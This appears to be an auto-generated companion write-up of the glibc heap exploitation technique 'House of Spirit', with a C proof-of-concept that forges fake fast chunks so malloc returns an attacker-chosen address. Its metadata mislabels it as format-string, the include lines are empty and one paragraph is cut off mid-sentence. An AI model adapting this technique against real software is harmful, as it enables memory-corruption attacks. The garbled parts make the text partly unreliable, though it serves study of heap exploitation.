# House of Spirit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-246C33D59BC03575`
> Repository: shishirsub10/hacktricks
> Original path: binary-exploitation/libc-heap/house-of-spirit.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/libc-heap/house-of-spirit.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** Unknown
**Difficulty:** 

## Description

Be able to add into the tcache / fast bin an address so later it's possible to alloc it

## Concept

Be able to add into the tcache / fast bin an address so later it's possible to alloc it

## Objective

Be able to add into the tcache / fast bin an address so later it's possible to alloc it

## Prerequisites

- This attack requires an attacker to be able to create a couple of fake fast chunks indicating correctly the size value of it and then to be able to free the first fake chunk so it gets into the bin.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Code
- Attack

## Phases

### analysis: Code

House of Spirit

```c
#include 
#include 
#include 
#include 

// Code altered to add som prints from: https://heap-exploitation.dhavalkapil.com/attacks/house_of_spirit

struct fast_chunk {
  size_t prev_size;
  size_t size;
  struct fast_chunk *fd;
  struct fast_chunk *bk;
  char buf[0x20];               // chunk falls in fastbin size range
};

int main() {
  struct fast_chunk fake_chunks[2];   // Two chunks in consecutive memory
  void *ptr, *victim;

  ptr = malloc(0x30);

  printf("Original alloc address: %p\n", ptr);
  printf("Main fake chunk:%p\n", &fake_chunks[0]);
  printf("Second fake chunk for size: %p\n", &fake_chunks[1]);

  // Passes size check of "free(): invalid size"
  fake_chunks[0].size = sizeof(struct fast_chunk);

  // Passes "free(): invalid next size (fast)"
  fake_chunks[1].size = sizeof(struct fast_chunk);

  // Attacker overwrites a pointer that is about to be 'freed'
  // Point to .fd as it's the start of the content of the chunk
  ptr = (void *)&fake_chunks[0].fd;

  free(ptr);

  victim = malloc(0x30);
  printf("Victim: %p\n", victim);

  return 0;
}
```

### exploitation: Attack

Create fake chunks that bypasses security checks: you will need 2 fake chunks basically indicating in the correct positions the correct sizes Somehow manage to free the first fake chunk so it gets into the fast or tcache bin and then it's allocate it to overwrite that address The code from guyinatuxedo is great to understand the attack. Although this schema from the code summarises it pretty good: {% hint style="info" %} Note that it's necessary to create the second chunk in order to bypass some

```c
/*
    this will be the structure of our two fake chunks:
    assuming that you compiled it for x64

    +-------+---------------------+------+
    | 0x00: | Chunk # 0 prev size | 0x00 |
    +-------+---------------------+------+
    | 0x08: | Chunk # 0 size      | 0x60 |
    +-------+---------------------+------+
    | 0x10: | Chunk # 0 content   | 0x00 |
    +-------+---------------------+------+
    | 0x60: | Chunk # 1 prev size | 0x00 |
    +-------+---------------------+------+
    | 0x68: | Chunk # 1 size      | 0x40 |
    +-------+---------------------+------+
    | 0x70: | Chunk # 1 content   | 0x00 |
    +-------+---------------------+------+

    for what we are doing the prev size values don't matter too much
    the important thing is the size values of the heap headers for our fake chunks
*/
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `binary-exploitation/libc-heap/house-of-spirit.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/libc-heap/house-of-spirit.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
